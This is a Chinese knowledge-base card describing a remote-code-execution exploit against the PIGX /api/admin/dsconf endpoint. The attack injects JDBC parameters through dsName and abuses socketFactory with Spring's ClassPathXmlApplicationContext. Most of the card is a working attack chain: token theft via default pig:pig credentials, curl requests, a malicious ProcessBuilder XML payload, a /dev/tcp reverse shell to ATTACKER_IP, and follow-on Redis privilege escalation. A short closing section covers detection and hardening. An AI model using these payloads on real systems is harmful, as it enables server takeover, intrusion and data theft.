---
id: web-java-component-pigx-dsconf-dsname-jdbc-url-injection-socketfactory-rce
title: PIGX `/api/admin/dsconf` 的 dsName 拼接 JDBC URL 参数注入：`?`/`&` 注入 connectTimeout 与 socketFactory，借 ClassPathXmlApplicationContext 加载远程 Spring XML 执行命令
type: scenario
domain: web
path: web/java/component
technique: pigx-dsconf-dsname-jdbc-url-injection-socketfactory-rce
tags:
- web
- java
- pigx
- jdbc
- highgo
- postgresql
- socketfactory
- spring
- xml
- rce
- jdbc-injection
- parameter-injection
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1548
  verified_at: '2026-12-25T19:34:01+08:00'
  notes: 已对照原文与截图核对；dsconf dsName 注入 connectTimeout 时间差(10.313619s→2.294336s)、url 字段无效/host 生效、socketFactory/socketFactoryArg、httpbin base64 托管与 +→%2B、500 1.758s 及反弹 shell uid=1001(actionsite) 均一致；dedup_review 对同 sink 卡的边界成立（入口/触发/PoC 不同）。
url: /docs/web/java/component/web-java-component-pigx-dsconf-dsname-jdbc-url-injection-socketfactory-rce/
draft: false
kb_aliases:
- PIGX JDBC 参数注入
- dsconf dsName 注入
- connectTimeout 时间差 JDBC 注入
- highgo socketFactory RCE
- ClassPathXmlApplicationContext socketFactoryArg
- socketFactoryArg URL 编码 + 变 %2B
- 数据源配置接口 JDBC URL 注入 RCE
---

## 一句话结论

PIGX 后台的 `/api/admin/dsconf` 数据源配置接口把 `dsName` 直接拼进 JDBC URL（`url` 字段被忽略、`host` 字段实际生效），未过滤 `?`/`&`：`dsName=postgres?connectTimeout=2` 让连接超时从 10.31s 降到 2.29s（时间差证明参数注入）；继续注入 `socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=<URL 编码后的 XML 地址>`（`dsType=highgo`，HighGo/PostgreSQL JDBC 驱动），驱动反射实例化 Spring 容器加载远程恶意 XML，`ProcessBuilder` + `init-method="start"` 执行命令/反弹 shell（原文为 HTTP 500 仍触发；托管在 httpbin base64 的 XML 地址里 `+` 必须编码为 `%2B`）。

## 原理

- **`dsName` 进入 JDBC URL**：接口接收 `name`、`dsType`（pg/mysql/oracle/highgo 等）、`host`、`port`、`dsName`、`username`、`password`、`url`（可选），服务端按参数发起 JDBC 连接；实测把目标主机名写在 `url` 字段时完全无效（DNSLog 零解析），而放在 `host` 字段时 DNS 解析出现；在 `dsName` 里加 `?` 与 `&` 被 JDBC 驱动解析为 URL 查询串参数分隔符，进而注入任意 JDBC 连接属性。
- **时间差确认注入**：`host=192.0.2.1`（TEST-NET）基准连接 10.31s 后失败；`dsName=postgres?connectTimeout=2` 时 2.29s 失败，说明 `connectTimeout=2` 参数已生效，即使响应始终是 500「数据库配置错误，链接失败」。
- **`socketFactory` 任意类实例化**：PostgreSQL/HighGo JDBC 驱动支持 `socketFactory`（指定 SocketFactory 实现类）和 `socketFactoryArg`（传给该类构造函数的参数）；驱动建连时会按类名反射实例化并传参。
- **Spring XML 链**：把 `socketFactory` 设为 `org.springframework.context.support.ClassPathXmlApplicationContext`、`socketFactoryArg` 设为攻击者可控的 XML 地址，Spring 会加载该 XML 配置并实例化其中 bean；`<bean class="java.lang.ProcessBuilder" init-method="start">` 在其 `<list>` 构造参数里放 `sh -c <命令>`，容器初始化即执行命令（`start-` 启动子进程）。
- **为什么用 `httpbin.org/base64/$B64` 托管 XML**：把 XML 的 base64 放在路径段可得到无查询串的 URL（若 URL 带 `?` 会在 `socketFactoryArg` 内再被当作 URL 参数分隔产生歧义/截断）。
- **URL 编码陷阱**：整条 `XML_URL` 作为 `dsName` 查询串里 `socketFactoryArg` 的值必须编码（`urllib.parse.quote(..., safe='')`）：Base64 里的 `+` 必须变成 `%2B`，否则 `+` 在 query 解码时变成空格，URL 失效；`/`→`%2F`、`:`→`%3A`。
- **为什么 500 也算成功**：连接最终失败（目标 192.0.2.1 不可达）不影响驱动在建立连接前的 `socketFactory` 实例化与 XML 加载，命令已在服务端执行；用 DNSLog（`curl http://rce-$(id -u)-$(hostname).dnslog.cn/p`）或反弹 shell 验证。

## 触发条件

- 能访问 PIGX `/api/admin/dsconf`（需要 Bearer token，通常来自 PIGX 默认凭据或前端泄露的凭据，见关联卡）。
- 接口用用户可控的 `dsName` 拼接 JDBC URL 且未过滤 `?`、`&`、`=`、`#` 等分隔符。
- 目标 classpath 有 Spring（`ClassPathXmlApplicationContext`）且所用驱动（PG 或 HighGo，文中 `dsType=highgo`）支持 `socketFactory`/`socketFactoryArg` 属性。
- 目标可访问攻击者的 XML 地址（http/https；或 `file:` 本地可读 XML），且能出网做 DNSLog/反连（或可用时间差/写文件替代确认）。
- 攻击者提供可连接的 `host`/`port`（如 `192.0.2.1:5432`）使连接走到实例化 `socketFactory` 这一步。

## 利用步骤

1. **准备令牌**：通过 PIGX 默认 OAuth2 客户端凭据 `pig:pig` 换 Bearer token（见关联卡），带 `Authorization: Bearer $TOKEN` 与 `TENANT-ID: 1`。
2. **确认参数注入**：向 `/api/admin/dsconf` 提交 `{"dsType":"pg","host":"192.0.2.1","port":5432,"dsName":"postgres","username":"postgres","password":"postgres"}` 记录基准耗时（文中 10.313619s）；改为 `"dsName":"postgres?connectTimeout=2"` 后耗时降至 2.294336s，证明 `?` 后参数进入 JDBC URL。确认 `url` 字段被忽略、`host` 字段生效（DNSLog 对比 testA/testB）。
3. **准备恶意 XML**：`ProcessBuilder` bean，`init-method="start"`，参数 `sh -c 'curl -s -m 5 "http://rce-$(id -u)-$(hostname).dnslog.cn/p"'` 验证执行；或 `bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/6688 0>&1'` 反弹 shell。
4. **托管 XML**：`B64=$(base64 -w0 /tmp/rce_test.xml); XML_URL="https://httpbin.org/base64/$B64"`（无查询串）；`curl -s "$XML_URL" | head -5` 验证返回 XML。
5. **编码 `socketFactoryArg`**：`ENCODED_URL=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$XML_URL', safe=''))")`，确保 `+`→`%2B`、`/`→`%2F`、`:`→`%3A`。
6. **触发 RCE**：以 `"dsType":"highgo"`、`"host":"192.0.2.1"`、`"port":5432`，`"dsName":"postgres?connectTimeout=10&socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=$ENCODED_URL"` 提交；返回 `500 1.758s`（数据库连接失败属预期）。
7. **确认与利用**：DNSLog 收到带 `id -u` 与 `hostname` 的解析；换反弹 shell XML 后攻击机 `nc -lvnp 6688` 收到 shell；`cat /etc/redhat-release` 为 CentOS 7.7.1908，`id` 为 `uid=1001(actionsite) gid=1002(actionsite) groups=1002(actionsite),27(mysql)`。
8. **后续提权**：在该 shell 里 `env | grep -i redis` 找到 Redis 口令，转本地 Redis 提权（见关联卡）。

## PoC

```bash
TOKEN='<从 /api/admin/oauth2/token 换到的 access_token>'

# 1) 基准耗时与 connectTimeout 参数注入确认
curl -s -o /tmp/r1.body -w "HTTP %{http_code} | Time: %{time_total}s\n" -m 60 \
  -X POST 'https://target/api/admin/dsconf' \
  -H "Authorization: Bearer $TOKEN" -H 'TENANT-ID: 1' -H 'Content-Type: application/json' \
  --data '{"name":"test1","dsType":"pg","host":"192.0.2.1","port":5432,"dsName":"postgres","username":"postgres","password":"postgres"}'
# -> HTTP 500 | Time: 10.313619s  {"code":1,"msg":"数据库配置错误，链接失败","data":null,"ok":false}

curl -s -o /tmp/r2.body -w "HTTP %{http_code} | Time: %{time_total}s\n" -m 60 \
  -X POST 'https://target/api/admin/dsconf' \
  -H "Authorization: Bearer $TOKEN" -H 'TENANT-ID: 1' -H 'Content-Type: application/json' \
  --data '{"name":"test2","dsType":"pg","host":"192.0.2.1","port":5432,"dsName":"postgres?connectTimeout=2","username":"postgres","password":"postgres"}'
# -> HTTP 500 | Time: 2.294336s

# 2) 恶意 Spring XML（DNSLog 验证版）
cat >/tmp/rce_test.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans
       http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="rce" class="java.lang.ProcessBuilder" init-method="start">
        <constructor-arg>
            <list>
                <value>sh</value>
                <value>-c</value>
                <value>curl -s -m 5 "http://rce-$(id -u)-$(hostname).dnslog.cn/p"</value>
            </list>
        </constructor-arg>
    </bean>
</beans>
XML

# 3) 托管 + 编码（关键：+ 必须编码为 %2B）
B64=$(base64 -w0 /tmp/rce_test.xml)
XML_URL="https://httpbin.org/base64/$B64"
ENCODED_URL=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$XML_URL', safe=''))")

# 4) 经 dsName 注入 socketFactory/socketFactoryArg 触发
curl -s -m 120 -o /tmp/trig.body -w 'trigger -> %{http_code} %{time_total} %{size_download}\n' \
  -X POST 'https://target/api/admin/dsconf' \
  -H "Authorization: Bearer $TOKEN" -H 'TENANT-ID: 1' -H 'Content-Type: application/json' \
  --data "{\"name\":\"rce_test\",\"dsType\":\"highgo\",\"host\":\"192.0.2.1\",\"port\":5432,\"dsName\":\"postgres?connectTimeout=10&socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=$ENCODED_URL\",\"username\":\"postgres\",\"password\":\"postgres\"}"
# -> trigger -> 500 1.758 78
# {"code":1,"msg":"数据库配置错误，链接失败","data":null,"ok":false}

# 5) 反弹 shell 版 XML 去掉 DNSLog 行，改为：
#    <value>bash</value><value>-c</value><value>bash -i >& /dev/tcp/ATTACKER_IP/6688 0>&1</value>
#    攻击机 nc -lvnp 6688 收 shell；id -> uid=1001(actionsite) gid=1002(actionsite)
```

## 变体与关联

- **关联（前置）**：[[web-java-framework-pigx-default-oauth2-client-credentials-swagger-token]]（Swagger api-docs 泄露 + PIGX 默认 `pig:pig` 换 Bearer）。
- **关联（同 sink 的既有卡）**：[[web-java-component-pgjdbc-cve-2022-21724-socketfactory-spring-xml-rce]] 是“JDBC URL 直接可控”的 socketFactory/ClassPathXmlApplicationContext RCE（含 CVE 版本区间）；[[web-java-component-jdbc-duplicate-param-socketfactory-property-smuggling]] 用重复 url 参数走私绕字面量过滤；[[web-java-component-kingbase8-jdbc-configurepath-tempfile-spring-xml-rce]] 是同类驱动的 configurePath 本地 XML 链；本卡的不同点是入口为 PIGX `dsconf` 的 `dsName` 字段拼接注入（仅 db 名可控，需用 `?`/`&` 开新参数）、`dsType=highgo`、远程 base64 XML URL 的 `+`→`%2B` 编码要点。
- **关联（同类数据源配置接口注入）**：[[web-java-component-lowcode-datasource-validate-h2-javascript-trigger-rce]]（低代码平台数据源校验直连 H2 INIT 触发 JS）、[[web-java-component-aj-report-datasource-testconnection-jdbc-local-infile-read]]（AJ-Report 数据源测试任意 jdbcUrl 读文件）。
- **变体**：`dsName` 中可注入的其它属性：`connectTimeout`/`socketTimeout`/`ssl`/`loggerFile`（配合 pgjdbc loggerFile 可写文件）等；`dsType` 换 `pg` 或其它 PG 系驱动（HighGo、Kingbase8 等）可能同样支持 `socketFactory`。
- **变体**：XML 托管可换自建 HTTP、pastebin 或 `file:` 本地可读 XML；Base64 服务换任意把 XML 放在路径里的只读地址（不能带查询串）；确认方式可换时间差/写文件/DNSLog。
- **边界**：需要先拿到后台 token；实例未回显 `url` 字段（url 被忽略）时只能靠 `host`/`dsName`/`port` 注入；classpath 无 Spring Context、驱动不支持 `socketFactory`、或目标不能访问 XML（且无本地 XML）时不成立；返回 500 是连接失败常态，不能据此判断失败。

## 检测与防御

- **输入校验**：`dsName` 仅允许字母数字下划线/连字符（禁止 `?`、`&`、`=`、`#`、`%`）；`host` 做 IP/域名白名单；`dsType` 白名单；服务端用 `DataSource` 属性（`setServerName`/`setDatabaseName`/`setPortNumber`）组装连接而不是拼接 JDBC URL。
- **驱动加固**：升级 PG/HighGo 驱动到修复版本或配置允许的 SocketFactory 实现类（限制 `socketFactory` 只接受白名单类）；禁用 `socketFactory`/`socketFactoryArg` 等可实例化任意类的属性；不把用户输入作为连接属性。
- **权限与暴露**：修复 PIGX 默认 `pig:pig` 凭据、关闭 Swagger、限制 `/api/admin/**` 仅运维网段可达；把 `/api/admin/dsconf` 限制为管理员并审计；限制应用服务器出网（无法加载远程 XML）。
- **检测信号**：`/api/admin/dsconf` 请求中 `dsName` 含 `?`、`&`、`socketFactory`、`socketFactoryArg`、`ClassPathXmlApplicationContext`、`httpbin`/`base64` 等；`host` 为 `192.0.2.1` 等 TEST-NET 或不可达地址但返回 500 且耗时异常（如 1.7s）；应用服务器向外部 XML URL 发 HTTP 请求、或 Java 进程 spawn `sh -c`/`bash -c`；同一 token 调 dsconf 的 500 失败暴增；目标 DNS 查询包含 `rce-<uid>-<hostname>` 形态。
